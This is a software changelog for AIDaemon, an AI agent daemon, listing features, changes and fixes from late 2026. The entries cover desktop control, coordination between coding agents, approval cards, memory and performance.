# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.30.3] - 2026-12-23

### Added

- **AIDaemon can use your Mac while it is locked**, one task at a time. Turn it on from your phone (Settings → "Use this Mac while it's locked") and enter the Mac's password in the macOS window. From then on, a task that needs an app asks your phone, which approves with your fingerprint, face or PIN. The screen stays covered, the task uses only the apps you allowed, and the Mac locks again when it ends or when anyone touches it. Mac app only.

- **Several agents can use your Mac at once.** Each has its own view, app and turn, and a named pointer of its own on the screen. Buttons, fields and keys go to an app where it is, behind your windows, without moving your pointer. One card names every app the helpers of a request need.
- **A request can split a job among hundreds of helpers.** `for_each` writes the work once for up to 300 items; eight run at a time and the rest wait their turn.
- **Desktop control works in any app you name**, your own browser with its sign-ins included, and reads apps built with Electron or Chromium, which showed only their window buttons before.

### Changed

- **A turn no longer waits for its request to be broken down.** The list of what you asked for is compiled beside the run instead of before its first model call (a wait of up to five seconds). When it arrives it joins the run and still decides whether the work is finished.
- **Memory loads faster before an answer.** Facts are scored beside the other lookups instead of ahead of them, and learning something new reads one stored vector again instead of all of them (each turn reloaded thousands). On a memory of 4,300 facts, about half the time. Past conversations, procedures and error fixes are ranked from small indexes, and only the ones chosen are read.
- **A fast pass for plainly harmless commands** (`decisions.mode.command_risk_clear`, off by default). A calibrated decision backend can clear a terminal command without the full model check when it is confident of no risk at all and of what the command does. `aidaemon decision-check commands` tries a backend on your own cases first.
- **Steps the model already knows run in one go.** Any tool call can carry the calls that follow it (`then`). They run in order, each with its own checks, approval and record, and stop at the first one that does not succeed. A later call can use what an earlier one reported, except in a shell command. An edit, its tests and the commit now take one model call instead of three.
- **One call, one question.** An Allow on the safety check's card also answers the tool's own rule about the same call, and stands for a retry of a call that never ran. Desktop steps that send nothing raise no card.
- **ChatGPT models reuse the prompt cache again**, so long conversations answer sooner and use less of your limits.
- **Less waiting around the work.** A locked Mac wakes its screen while your phone has the question, so an approved task starts seconds sooner. On the desktop, the list of what a request needs comes with the first action instead of in a model call of its own.
- **Desktop work takes fewer model calls.** `computer_use` batches can look first by themselves, so a request that names its keys goes in with one call, and `expect` names the text the app must then display: the tool waits for it and confirms it, instead of the model looking again. With `reply`, the model writes its answer beside the input and a confirmed result sends it without a second model call. Every check on an answer still applies. Runs of digits and `replace_text` are single steps.

### Fixed

- **A model writing a long file is no longer cut off after 88 seconds.** Only the reply's text counted as a sign of life, so a tool call that took longer to write (a big page, a long file) was dropped as "no answer" and written again by a fallback model. Reasoning and tool calls count now, including SubQ's hidden reasoning. A request that shows nothing at all still moves to the fallback after the same time.
- **"Yes" is read with the question it answers.** When AIDaemon asked "Did you mean Jordan?" and you said yes, the safety check saw only your messages, held the send as the wrong person and asked again. In your private chats it now also sees the message you replied to, marked as AIDaemon's words: it explains your answer and is never a permission by itself.
- **The safety check knows which field text goes into.** Text typed where the focus already is was described as "a text field", so the check could pause it. It and the card now name the field, and when the field has no name the agent has to point at it before you are asked.
- **A reply no longer hangs when the network changes under it.** Switching networks or waking the computer could leave a dead connection to the model, and the run waited over a minute for the system to give up on it. The connection is now checked every 10 seconds while a request is open, so the run retries on a new one after about 20 seconds. A model that takes long to answer is not cut off.
- **A response cut at the download limit is no longer reported as whole.** `http_request` said "N of N characters shown; 0 omitted" when it had stopped reading at its size limit, and `web_fetch` said nothing. Both now say the end is missing, that a saved copy lacks it too, and how to get it.
- **Long web pages are read by section, with nothing skipped.** `web_fetch` returns at least 25,000 characters and, when a page is longer, lists its later sections with where each starts, so the agent goes straight to the part it needs. Section titles that sat beside an "edit" link (all of Wikipedia's) no longer vanish from the text. A large request that was cut to the model's limit used to tell the agent to go on from where the request ended, passing over text it never saw; it now goes on from where it stopped.
- **Desktop control uses your own browser.** With several copies of a browser running, one started by an automation tool could be taken for yours, signed in to nothing. Yours now comes first, and `computer_use` can also name a copy by its process id.
- **Answers no longer stall on a busy Mac.** The background service ran below every app, so while something else kept the processor busy, loading memory could take many seconds before an answer. It now runs like an app (`ProcessType` `Interactive`). An existing install picks this up by itself: the first start after the update restarts once more.
- **Browser work is credited to the page it was done on.** A form sent on a page the request named was not recognised as sent, because only opening a page recorded its address: the run was sent back for proof twice, and could end as "partial" or blocked. Clicks that change something, fills, scripts, reads, waits and unsent screenshots now record the live page's address.
- **The browser waits for the page a click leads to.** A click returned at once, so what was read next was often the old page and had to be read again. It now returns when the new page is there or the current one has reacted, and reading the page a form leads to counts as seeing what sending it did.
- **"Always allow" on a coding agent's tool covers that tool alone.** It was saved as the first word of the tool's title, so allowing one MCP tool allowed them all.
- **A command run from a startup folder no longer asks about files elsewhere.** The check follows `cd <folder> &&`, and a line range such as `sed -n '320,360p'` is not a file.

## [0.30.2] - 2026-12-14

### Added

- **The VR room.** Your conversations and their agents in space, on a headset, at vr.aidaemon.ai: a command deck in orbit where each conversation is a room and each agent a Peek at its own workstation, showing what it is doing, what waits on you, and the work passing between conversations. Talk with the room's voice, or point at an agent, call it over and talk with it directly; it thinks aloud while you wait. Approvals are answered from the headset, and a control panel reaches Memory, Automations, Settings and System. Works with hand tracking, controllers, or a mouse in a desktop browser.
- **Pair a headset by the code it shows**, as a TV pairs: open the VR page, type its code in the app (Settings → Paired devices → Pair a headset). A headset can watch, chat and approve, never more: no shells, no live views, whatever it asks for.
- **Choose a project's folder from any device.** On the phone, the web app or a computer paired to another computer's AIDaemon, Browse… next to a project's folder opens the daemon computer's folders: open one, go up or home, show hidden folders, see which are git repositories, make a new folder (inside your home folder), and Use this folder.
- **A whiteboard in the VR room.** A sheet of glass within arm's reach, drawn on with a fingertip (hand tracking), with the agents visible behind it. Talk at it and the voice hears you freely, sees the drawing and pins ideas on it; "Ask the agents" sends the drawing to the room you are in, or starts a conversation. "New idea" starts a conversation from what you say.
- **More from the headset.** The control panel reads the conversation you are in, and opens, archives and restores any of them; a turn can be stopped.
- **Meta Model API as a model provider.** Connect it with an API key from dev.meta.ai: Muse Spark 1.3 answers, Muse Ember 1.1 does quick work and Muse Wonder 1.0 the hardest. Meta accepts only automatic tool choice, so a call that needs one tool is offered just that tool.

### Changed

- **Faster restarts and first connects.** Starting no longer reads the whole encrypted database (a check that took minutes on a large one now runs in the background once a day), the System page's model-call count reads only its 24 hours, and a client's first view waits for the slowest of its reads instead of all of them in turn.
- **Long runs save much faster.** A run's checkpoints write only what changed instead of the whole conversation each time: a 100-step run spent 15 to 45 seconds saving, now under a second.
- **Ended runs are pruned with your history.** Their journals and checkpoints were kept forever (and with them conversation text past `messages_days`); each conversation's latest run and any run still waiting are kept.
- **Settings that widen what AIDaemon may do** (full access, a higher permission level, authority, e-ink access, SSH over remote access) are confirmed on a card on the device that asked, as other guarded settings are, so an old paired browser or headset no longer leaves nowhere to approve them.
- The app is built on Native Shell 0.9.
- **Nodes hear back sooner.** A Node's long-poll on its outbox or a turn's events returns the moment the reply or announcement is committed, instead of at the next 100 ms re-check of the database (a re-check each second stays as the fallback). Spoken replies start about a second sooner: a `say` process is started ahead of the next reply, and the speaker shaping ffmpeg did is done in process, so `[nodes.speech]` no longer needs ffmpeg.
- **Fewer copies per model call.** The request's token estimate counts the serialized transcript without copying it, and the starting context is copied once instead of twice.
- **The prompt cache survives background summaries.** The context-availability line after the core prompt no longer carries the summary cursor, which changed with each summary pass and invalidated the cache for every archived turn after it.
- **`policy_metrics` reports what is measured.** It lists the tools offered per turn, prompt-size estimates, context-scope guard interventions, failed-task tokens, invalid model payloads and harness eval scores; the 18 routing, no-progress and deferred-reply counters nothing incremented (always 0) are gone.

### Fixed

- **Fewer needless approval cards from coding agents.** A coding agent working in the background has its calls checked against your request before asking you, as a turn's own calls are; `git grep` and `git -C <folder> …` count as only reading, as `git log` and `git status` do; and Antigravity 1.5.30's calls to AIDaemon's own coordination tools pass without asking again.
- **An approval's notes leave once it is answered.** "Needs you in …" and "The approval just appeared or moved" stayed for their six seconds after the approval was answered, over the top of the conversation on a phone.
- **A question about running work, asked just as the work ended, is answered.** It got "Working in the background: I'll send the results when it's done" and nothing more.
- **A run that repeats the same successful call before each stop is ended** by the idle-continuation limit, instead of each repeat counting as new progress.
- **An automation change is never dropped behind a list read**, and a page whose read a daemon restart never answered no longer stays reading.
- **Agents in the VR room no longer stand inside each other.** Each has its own space, clear of the others, of you, of the control panel and of one you called over.
- **Background summaries fire at the size you configured.** The history threshold was converted with the summarizer model's token correction instead of the conversation model's, so with a separate fast model a summary could run at well under (or over) the configured size.
- **A tool result can no longer be sent without its call.** When message ordering removed an assistant's tool calls (one right after a system note), their results stayed behind and a provider could reject the request; they now go with their calls.
- **Old turns evicted from a long conversation stay evicted.** When even the newest archived turn was over budget, the history anchor reset to the start, so every later turn fetched, rendered and evicted the same turns again.
- **The daemon's memory no longer grows with every conversation it has served.** Rendered prompts, rendered turns, history anchors and working-memory windows are kept for the most recently used conversations (64 and 128) and rebuilt from the store after that; erasing a conversation drops them at once. Finished background commands' trust records, re-engagement records past their window, usage-limit notes with no reset time and coding-agent asks whose judgment was cancelled no longer stay in memory.

### Removed

- **Policy settings that did nothing:** `tool_filter_enforce`, `uncertainty_clarify_enforce`, `context_refresh_enforce`, `autotune_shadow`, `autotune_enforce`, `uncertainty_clarify_threshold` and `pre_execution_supervision` were read by nothing (the "Policy tuning" job adjusted a threshold no code used). Configs that set them still load.
- Unused dependencies of `aidaemon-runtime-core`, `aidaemon-runtime-base` and the channel crates, and dead code: the empty-response retry path of message building (never enabled), the budget layer's stall and same-tool checks (always zero; the kernel's guards stop repeated calls) and a second copy of the scheduled-run extension rule.

## [0.30.1] - 2026-12-08

### Added

- **Approval cards reach you wherever you are.** A card left unanswered for a minute also shows in your private chats with each connected bot (Telegram, Slack, Discord, including bots connected at runtime), not only where it was asked: a request from the app can be answered from Telegram and the other way round. The first answer anywhere wins, and the other copies close saying where it was answered. Never in a group chat; goal confirmations stay where they were asked. A copy opens naming where the card was asked. A settings change waiting on a paired device is never approved from a chat: after the same wait, your chats are told it waits, with no buttons. Questions from MCP servers reach your chats the same way, and a question asked in a bot's chat now shows in the apps too. A card asked in the apps goes to your chats at once when no app is connected. A late press on a card already answered elsewhere says where it was answered and changes nothing. `[approvals] reach_owner_chats` (on) and `reach_owner_chats_after_secs` (60; 0 shows it at once).

### Fixed

- **A command that creates a new folder no longer fails before it runs.** When a request named a folder several levels that did not exist yet, the shell was started in a missing directory and the command failed with "No such file or directory"; it now starts in the nearest folder that exists.
- **A Code conversation with its own worktree works there when AIDaemon does the work**, not only when a coding agent does: AIDaemon's own edits and commands use the conversation's worktree and branch instead of the project's folder.
- **A command's approval card says where it runs**: its working folder, not only the backend's workspace.
- **A step that ran and failed is no longer reported as not started.** A script that ran and exited with an error counts as an attempt, so the reply says it failed instead of "I didn't start this part".
- **The run meter leaves time waiting for your answer out of the run's minutes** and states it apart, so a run is no longer said to have taken six minutes when five of them were your approval.

## [0.30.0] - 2026-12-07

### Added

- **Connect Google Workspace from the app.** Settings has a plain-words Google Workspace setup: sign in once and Gmail, Drive, Calendar and the other Workspace services connect as remote MCP servers over the stateless Streamable HTTP protocol (2026-07-28). One Google sign-in can connect several accounts, tokens refresh past the hour, a sign-in approved on a phone finishes from its pasted address, and a connected account shows as one row in Settings → MCP servers.
- **Servers can ask you questions.** A remote MCP server's form or multiple-choice request (elicitation) is shown as a card on Telegram, Slack, Discord and the app and waits up to seven days for your answer. A server's own confirmations (Gmail asks before every item it trashes) can be answered for the whole conversation instead of once per item.
- **Pick several conversations at once.** The sidebar has a selection mode (from a row's menu, the Select glyph, Cmd/Ctrl-click or Shift-click) to archive, move, pin or delete conversations together; a delete has Undo, and a search's matches can be selected in two presses.
- **Updates in Settings.** Settings → General → Updates shows the running version, what the last check found (with What's new), Check now and Update now, and lets you choose whether new versions install automatically, wait for you, or aren't checked for. The daily update check asks aidaemon.ai, which counts installs (version, OS, CPU, first check of the day; no IP or identity), unless you turn Count this install off.
- **The model can set how long a command waits.** The terminal takes `timeout_s`: a 10-minute build returns its result in one call instead of moving to the background after 30 s and being checked again and again. A `check` can wait for the work to finish the same way (`wait_s` for coding agents), and a confined build runs as long as its call asks. Capped by `[terminal] max_wait_secs` (25 min); it bounds one call's wait, never the command.
- **A run meter.** After each round of tool calls the model sees one line of facts: its turn, context size, the run's tokens and minutes spent (`[agent.engine] meter`, on by default).

### Changed

- **Long runs no longer carry every old result.** Past a run room of whole messages (`[context_window] run_context_tokens`, default 24,000 tokens: first cut near 100K for a typical turn) the oldest tool results become short stubs that say what they were and how to read them again; the model's own notes and the newest round stay whole. A follow-up carries the previous turn's newest results verbatim within a budget, the older ones as one-line summaries.
- **The harness no longer tells the model to give up.** At 80% of its budget an owner's run is told the extension it would get when it keeps making progress, instead of to wrap up; a run that keeps doing new work is no longer stopped as stuck; budget, timeout and retry notices say what the code does.
- **Approval cards wait for you.** Approval, goal, Autopilot and sign-in cards no longer expire and skip their step; a tool call's time limit does not run while you are asked.
- **Allow this session covers the request's shape.** An `http_request` grant covers its method, host and path with identifiers generalized, and a schedule edit's grant covers editing any automation's schedule for the rest of the conversation.
- **A remote MCP server that refuses requests is paced** (HTTP 429/503 or any structured refusal), instead of being called again at once.
- **The untrusted-call check is asked once per kind of call**, not once per item: trashing a hundred threads after reading mail is one check.

### Fixed

- **A message sent while the work runs is never lost or invisible**, around a daemon restart included.
- **Coding-agent conversations keep their session.** A second quick message goes on in the agent's session instead of starting another; `/clear` starts the next session fresh; a session the agent cannot load is set aside; a refused command no longer ends the run; a continuation of an older request runs as that request and sees its exact messages.
- **A provider failure reads in full.** When every model fails, the reply names each model tried and why, the main model first; a slow main model is retried when every fallback is out of quota.
- **A new conversation starts once however often Send is pressed** on a slow link.
- **Helper cards show the helper's reply**, and executors keep the terminal and browser beside coding agents.
- **The kernel no longer cuts the middle out of results** the daemon had already sized for a large-window model.
- **Telegram forum topics are each their own conversation**, and a Slack text command acts on the conversation its reply is in.
- **A deploy reloads the daemon** even when one of the daemon's own runs started it.
- **`db_probe` is no longer refused** by the database guard.
- **Memory:** facts derived from a connector carry their origin, expire after 30 days unless confirmed, and are purged with their history when the connector is disconnected.

## [0.29.1] - 2026-12-06

### Fixed

- **Less work on each update from the daemon.** The sidebar's order, its source filter and each row's "lined up" state were worked out again from every conversation on each update, an open agent's step included; they now follow only changes to the list. A conversation's runs are kept by conversation instead of filtered from every run for each row. An open agent's record, read again at each step, no longer counts as a change to the list. An opened fold of an agent's finished work adds a line per new step instead of making all its lines again, and a kept conversation's transcript, while hidden, waits until it shows instead of being rebuilt on every update.
- **Pages switch at once.** Conversations and the Memory, Settings, Automations, Files, Terminal and System pages were built from scratch each time you went to them. They are now kept once built and only shown again, as you left them and scrolled where you were: going back to one changes about a hundred elements instead of thousands. The last six conversations stay kept.
- **Back from a project is quick again, and Memory opens at once.** Long lists were made whole each time they showed: the sidebar's conversations (about 450 here: 180 ms in a desktop browser on Back from a project, longer on a phone), the Memory page's 2,000 memories (a one-second freeze, again on each filter keystroke or Edit) and a folder's files (up to 2,000). They now make 60 rows and the next ones as scrolling nears them: Back takes about 50 ms, Memory makes 4,700 elements instead of 56,000.
- **A Claude Code run ends after its final answer when its task and a note arrived together.** Messages Claude Code takes between turns come back as one echo; the run counted it as one message, kept waiting for the other, and its row read "No output for 3m" with Stop after the agent had finished. Each message an echo carries is now counted as taken.

## [0.29.0] - 2026-12-05

### Added

- **See messages between conversations, and who leads.** A message another conversation's lead sent shows in the conversation that got it as "Message from <conversation>" (or "Answer from …") with its words set apart, never as this conversation's reply, and the conversation that sent it shows what its agent sent ("Sent to <conversation>"); both stay in their history after a restart and show as they happen. When another agent becomes a conversation's lead, a line across the transcript says so ("Claude Code leads from here · Codex stays in the conversation"), so the request it was sent never looks like a repeat. Client protocol 1.82 and 1.83.
- **Continue with another agent when the lead can't go on.** When a conversation's coding agent stops or fails (its plan ran out, its provider is down; stop a hung one first), its run offers **Continue with <Agent>** for each other ready agent beside Try again. That agent leads the conversation from then on and gets your request again, told how the earlier agent's run ended and what it changed; the earlier agent stays in the conversation's group.
- **Leads of a project's conversations message each other.** A conversation's lead can write to the lead of another conversation of the same project (one `list_conversations` names): to ask it to wait, to take its changes into a release, or to agree who does a shared step. A lead that is working gets the message with its next coordination step; when none is working there, the daemon starts that conversation's lead with it; the sender can wait for the answer, and an answer that comes after it stopped waiting starts the sender's lead again. The message is shown as the other agent's words, never as yours, and changes nothing about what the woken agent may do; a lead started six times in a row by other conversations without a message from you is not started that way again until you write to its conversation. Only your own private conversations take part, and only ones a coding agent answers.
- **A working agent's row shows what it is doing at a glance.** In place of the same pulse for every run, its mark is drawn by the kind of step it took, with a small motion of its own: an open book whose lines light in turn while it reads, a lens while it searches, a pen while it edits, a prompt with a blinking cursor while it runs a command, a globe while it looks online, a speech bubble with typing dots while it talks to other agents or conversations, a muted clock while it waits. A lead waiting for another agent or another conversation's answer now says so ("Waiting for KESTREL-41 to answer") instead of "Messaging another agent" for minutes. The mark holds still with reduced motion. Client protocol 1.80.
- **Work lined up says it has not started.** A coding agent's run waiting behind its agent's working run, its folder or a free slot reads "Waiting to start" with a still clock in the run view, the sidebar, the Agents button and the composer, instead of looking like it works. Client protocol 1.81.
- **A conversation's group stays when its lead changes.** The agents the lead delegated to (with their sessions), the group's board and its open questions stay with the conversation when you make another agent its lead, and the new lead is told who they are.
- **Choose how hard a coding agent thinks.** Settings → Models: under each coding agent's Model, a **Thinking** picker lists the levels its model offers (Claude Code's effort, Codex's reasoning effort, Antigravity's thinking level), with "Its default" first. The choice follows the model: a model that lists no levels shows no picker, and switching to a model that does not take the saved level drops it, so the agent runs at its own default. Kept in `config.toml` as `[cli_agents.efforts]`. Client protocol 1.77.
- **Change which coding agent leads a conversation.** In a conversation set to a coding agent, the composer's "To:" picker offers **Make <Agent> the lead** for each other ready agent (Claude Code, Codex, Antigravity CLI, OpenCode and the rest). The conversation, its project and where it works (its own worktree or the project's folder) stay; your next message goes to the new lead. The agent that led before stays in the conversation's group as a member: the new lead is told how its last run ended, its plan and the files it changed, and can message it or have it go on in its own session. Making an earlier agent the lead again goes on in its own session, told what happened meanwhile. While the agent leading now still works, the new lead starts when it ends. An agent whose plan is out of usage says so in the picker and can't be picked there until it resets; starting a new conversation with one is refused the same way, with nothing sent.
- **Coding agents see what your other conversations in a project are doing.** A coding agent can ask (`list_conversations`) which of your conversations in the same project are working, waiting on you or idle, which agent each is set to, what each changed that is not merged yet (its own worktree's branch, or its share of the shared folder's changes) and where that meets its own work, so it checks before it merges, pushes, deploys or restarts a shared service. Only your own private app conversations are listed. `db_probe --coordination` counts how often agents check before such actions.
- **Tidy your memory from the app.** Settings → Memory marks memories that look like duplicates ("Similar to …") with **Merge** and **Keep both**, and a memory the assistant inferred has **Confirm**. A background hygiene job finds those overlaps, folds duplicates, flags numbers that disagree, and archives facts that are never used. Client protocol 1.74.
- **Phone pairing from a link asks first:** opening a pairing link in a phone's browser offers **Open the app** (the AIDaemon app on Android or iOS, back to the browser if it is missing) or **Continue in browser**, and nothing is paired until you choose.
- **Search finds a conversation by its project's name and by who works there,** and a Code conversation's row names the coding agents that worked in it by their marks (OpenCode has its own). Client protocol 1.75.
- **Approvals say what they cover:** a card offers its exact call, or a typed scope (acting on one site at one level, one tool of one MCP server, one app) for once or the rest of the chat, and shows bounded details. A local dev site the work started keeps that provenance. Browser form fills know each field's type, and GET forms submit within their scope.

### Changed

- **A note you send a coding agent mid-run is answered in the chat with its own words:** the reply shows what the agent said after reading it, or that it has the note and reads it when its current step ends, instead of a fixed "you sent this note directly" line. A command step names every program it runs ("Running sed and cargo").
- **A coding agent's row says whether it works, waits or is quiet, for every agent.** It shows its open step and for how long ("Running cargo · 4m"), the work it left running while it waits for it ("Waiting · Wait for CI · 7m"), what it last said while it thinks between steps, and "No output for 4m" in the warning colour once it printed nothing that long with nothing open. Before, a Claude Code run waiting 10 minutes on CI read "Running grep".
- **Claude Code takes your messages while it waits on its background work.** A turn it ends with a background command or monitor still running no longer closes its input, so a question sent then is answered in seconds, not after the wait.
- **A message to Antigravity or OpenCode reaches it while it works**, in every mode, as Claude Code does: it joins the running work at its next step instead of waiting for the run to end. Any other agent over the Agent Client Protocol that offers `_session/steering` takes it the same way. A message the agent turns down mid-run goes to it as soon as its turn ends, before the run closes. Gemini CLI, which cancels its running work for a new message, still gets it when the run ends.
- **App text is set in Atkinson Hyperlegible Next** on the web, desktop and Android (letters that are easily confused are drawn apart), about a point larger; iOS keeps San Francisco.
- **The app is faster and quieter when idle:** desktop builds are fully link-time optimized, timers sleep while nothing happens, a streamed word or a tool's output redraws only its own part of the conversation, the web build's code is optimized further, and the web live view's frames no longer pass through base64.
- **A project's sidebar** leads with Back and its name, its folder's path under the name and a folder button (its files, or Add a folder) beside Archived and ⋮ (with Copy folder path); on a phone a + on its Conversations header starts a new one.
- **The details pane is reachable at every window width:** a medium window opens it as a drawer from the header's button or Mod+I.
- **A coding agent's run result stays in its chat's history** across restarts, and a message you send straight to a coding agent in its thread gets no extra chat reply from the assistant (the run's row and thread show the exchange). Messages to a coding agent's thread work with no model connected.
- **Memory learns only from what you said yourself,** quoted and asserted, not from what the assistant or a tool wrote.
- **A coding agent cut off by restarts you asked for** (a deploy, a service restart) resumes from its session up to three boots in a row; after a crash it still resumes once.
- **A coding agent's run shows how much of its input came from the cache:** the run's details read like "3.8M tokens in (3.7M cached), 14.4k out · $1.84". The input count sums every model call in the run, and each call reads the whole conversation again, so a long run counts millions; most of that is read back from the provider's prompt cache at a fraction of the price, which the cost already reflects. Claude Code and Codex runs say it. Client protocol 1.79.
- **OpenCode** lists the models its config offers, says when its stream stalls, can read a file shared with it from outside its folder, and a refusal by AIDaemon's own check is said as AIDaemon's.

### Fixed

- **A coding agent's background work is never named by its command line,** which can carry a credential: its row names it by the step that started it.
- **A restart that cuts off several jobs of one conversation tells it once:** one notice lists each job and what happens to it now, instead of one notice per job.
- **A hosted Claude Code run no longer ends before it reads its task or your note:** a turn that ends while something you sent is still unread ends that turn, not the run, and a resumed session first answers what its last run left queued.
- **Automations no longer report "needs attention" for work that finished, or post twice.** A background job an automation starts (a build, a deploy) stays part of its run: the run waits for it to end instead of handing it to your chat, with no fixed time limit (a job that stops making progress is stopped). Its coding-agent runs stay under the automation, not in your chat's list of runs.
- **A scheduled run a restart cut off is run again** when it had changed nothing yet. Saves to memory now count as changes for that check.
- **Stopping the daemon lets automations stop cleanly:** a running automation is marked as stopped on request, not failed, and nobody is notified. At the next start it resumes once, told what it already changed, when every change it made has finished; otherwise it waits for you as before.
- **A quiet background job a working run still uses (a test server) is no longer stopped** while the run works; one a cancelled run left behind is.
- **A phone paired over remote access can sign in afterwards;** it used to be refused at every later connection ("can't reach the daemon").
- **Erasing a conversation** (Delete, `/wipe`) also erases its coding-agent runs' records and steps; ones an earlier erase left behind are removed at start.
- **Stopping a run stops the coding agent it was waiting on,** instead of leaving its process running untracked.
- **A watching automation's review cut off by a restart** closes as interrupted, not failed, runs again within minutes and says so plainly ("was interrupted before it decided anything"), instead of "didn't finish (decision missing)" a whole interval later.
- **Work continued in the background keeps who asked for it:** an owner's private request is never continued as an internal channel, nor a guest's as the owner's; owner-only automation controls work from every channel.
- **Every tool call that may change something is recorded before it runs.**
- **A message to a coding agent in full access reaches it while it works.** It used to wait until the run ended ("Send when Claude Code finishes"); Claude Code and Codex now take it into the running work, as they do in the checked modes, and Stop interrupts their turn rather than ending the process. A full-access Codex run still uses your own Codex settings. Agents over the Agent Client Protocol (OpenCode, Antigravity, Gemini) still get the message when their turn ends.

## [0.28.0] - 2026-12-03

### Added

- **Teams of coding agents.** When a conversation's lead agent hands work to other agents, the exchange shows as one card: how the team stands (working, waiting, needs you, failed, then how it ended, what changed and how long), a lane per agent under the agent that delegated to it with Stop, and the team board's newest posts. The Agents tab shows the same board in full. Members post notes that reach the others on their next call, new members start briefed on who else works and the board so far, and overlapping edits are caught as each file is written. A member can ask the owner a question with typed answers, answered in one press from the card; the owner is notified (a note in the app, else a system notification naming the conversation, never the question). The owner can message one member, which goes on in its team, including after a restart. Client protocol 1.73.
- **Turn a backup model provider off without removing it.** Settings → Models: each backup provider has **Turn off** / **Turn on**. An off provider keeps its key, models and place in the order, shows "Off", and is never tried (nor lends its key to decisions or image generation) until it is turned back on; it takes effect on a reload. The assistant can do the same (`manage_config` `disable_failover_provider` / `enable_failover_provider`); in `config.toml` it is `enabled = false` on a `[[provider.fallbacks]]` entry. Client protocol 1.72.


### Changed

- **Post-quantum key exchange.** Every TLS connection the daemon and the apps open (model providers, websockets, remote access over iroh, including the web app in a browser) offers the hybrid X25519MLKEM768 first, so a session recorded today stays sealed against a future quantum computer. The Telegram terminal's relay and the Kindle bridge add ML-KEM-768 to their own end-to-end handshakes (terminal relay v2, bridge protocol v2); older pages still connect.
- **The terminal relay has forward secrecy and a key per direction:** each session's keys come from a fresh daemon key, so a later leak of the daemon's long-term key does not open recorded sessions, and the Mini App link says the daemon speaks v2 so the relay cannot talk the page down.
- **Coding agents survive a daemon restart:** each run is tagged before it starts, so a restarted daemon finds and ends the processes a crash left behind, then resumes a cut-off agent once when that is safe; a planned restart lets running agents save their sessions first.
- **App:** one set of components by role for every screen (buttons, links, destructive actions with a confirm, metadata sizes, an agent's state in one colour, the same words for the same thing); a chat's Terminal tab starts its shell only while it is in sight, and conversations' shells are listed and ended under Terminals.
- **App sidebar on a phone:** project drag handles show only after turning on Reorder (so rows scroll), the Settings dot opens Automations when that is what needs you, and chat rows name their platform.
- **A released member worktree holds what its agents wrote,** not build output: other new files are kept aside on a ref of their own and never merged.
- **Releases and CI take about half the time.**

### Fixed

- **Terminals:** a lagging output stream, a host reconnect or a resize no longer garbles or stalls a terminal (one reset-and-reattach path, ordered resizes, scrollback kept across full-screen programs); one stalled shell no longer blocks the others; the terminal host starts once even when two daemons race.
- **Windows:** processes the daemon started end with it, even when it is killed or crashes.
- **A Kindle's terminals keep their owner across daemon restarts,** and revoking a Kindle closes its terminals even before it signs back in.
- **The web app loads after a release** even from a tab or cached copy opened before it.
- **One panic in the log writer no longer breaks every later log line** (after a full disk).
- **Security (Telegram terminal):** the Mini App now checks that the daemon key it is handed hashes to the pinned fingerprint; before, the relay could have paired its own key with the real fingerprint. Update the daemon and reopen the terminal.

## [0.27.3] - 2026-12-02

### Added

- **A Code conversation can work in its own git worktree.** Starting a new Code conversation, choose where it works: the project's folder (the default) or a worktree and branch of its own, so several conversations can change one repository at once. A conversation also gets one by itself while another conversation's run holds the folder. A new worktree gets the untracked files the checkout's `.worktreeinclude` names (`.env` and the like, copied, never run), a port of its own (4100–4999) for any server it starts, and the owner's setup command for that project (`cli_agents.worktree_setup`, never a script from the repository). From the conversation's Changes, **Merge into** the checkout's branch, **Check out locally**, or **Update from** the checkout's branch (the agent merges, settles conflicts and commits); a squash-merged branch counts as merged and the conversation goes back to the checkout. A new conversation can **Start from** another conversation's branch. Worktrees survive daemon restarts, are released when their conversation is archived or deleted, and only the most recent ones are kept. Files in such a conversation read its worktree. Client protocol 1.69 and 1.70.
- **See how much of each coding agent's plan is left.** Settings → Models → Coding agents shows each window's remaining usage and when it resets under Antigravity CLI (its weekly and 5-hour limits per model group, from `agy usage`) and Codex (its plan's windows), with "Out of usage" when one is spent. Read when Settings opens, at most once a minute; nothing shows for an agent on an API key. Client protocol 1.71.
- **Work goes around a coding agent whose plan is spent.** Before launching one, AIDaemon reads its usage (at most once a minute): when every group of its models has a window used up, it is not started until a window resets, and a lead agent is not offered it. One with a window under 20% is named to the lead as running low, to keep long work elsewhere. Antigravity CLI now gets the same check after a failed run that Codex had.
- **SubQ.** Savant as a chat provider (its Chat Completions dialect is picked from the `api.subq.ai` host) and Snap as a decision backend (`[decisions] backend = "subq"`, using the SubQ chat provider's key when `[decisions]` has none).
- **`aidaemon decision-check`** asks the configured decision backend the fast egress check's question for each case in a JSON file and prints how many legitimate calls would clear and how many that must be held would wrongly clear, so a backend can be checked before the fast check relies on it.
- **App: a Paste key in the phone terminal's key bar,** since a phone's paste menu does not reach the terminal (bracketed when the program asked for it).
- **New brand.** New logo and app icons on every platform, the macOS installer icon, the pull-to-refresh mark, and fonts per surface (Figtree wordmark; Inter in the web and desktop app; the system font on phones). The product is named AIDaemon wherever it is shown; release download file names are unchanged.

### Changed

- **The app is on Native Shell 0.8.0 from crates.io,** dropping the temporary upstream Git pin (`[patch.crates-io]` and the `nsh_send_composing` build flag), with CI and releases using the matching `nsh` 0.8.0 CLI and prebuilt runtimes.
- **The fast egress check runs on any decision backend that declares calibrated confidence** (Gemini, TypeSafe, SubQ), not only Gemini's default model; it still never refuses a call.
- **Code tab follow-ups:** a follow-up the lead already answered is skipped (its card says why), a run waiting for its folder names the other conversation holding it, and leads are offered only agents whose readiness check passed.
- **Files a run sends from outside its folders** (an agent's scratch space) are sent as copies, so a later change never alters an earlier message.
- **A coding agent's refused run says the agent's own reason,** not only its exit status.
- **Making a provider that takes no key (ChatGPT) the main one** keeps the outgoing main provider's key.

### Fixed

- **Faster daemon start:** the resume check at every start scanned every run kept (1–3 s in the logs); `run_states` is now indexed by `updated_at`.
- **A turn that goes straight to a conversation's coding agent** no longer loads and renders the conversation's history for a model that never runs.
- **A follow-up the daemon writes from the owner's message in a run's thread** is no longer held by the untrusted-content check.
- **App:** a conversation's header and Changes catch up when its agent starts or stops; a reply that starts a new agent session moves the composer to it; long branch names stay inside their pane; on a medium window, Changes and steps opens the details drawer; the Code screen's reads no longer re-run themselves.

## [0.27.2] - 2026-11-30

### Changed

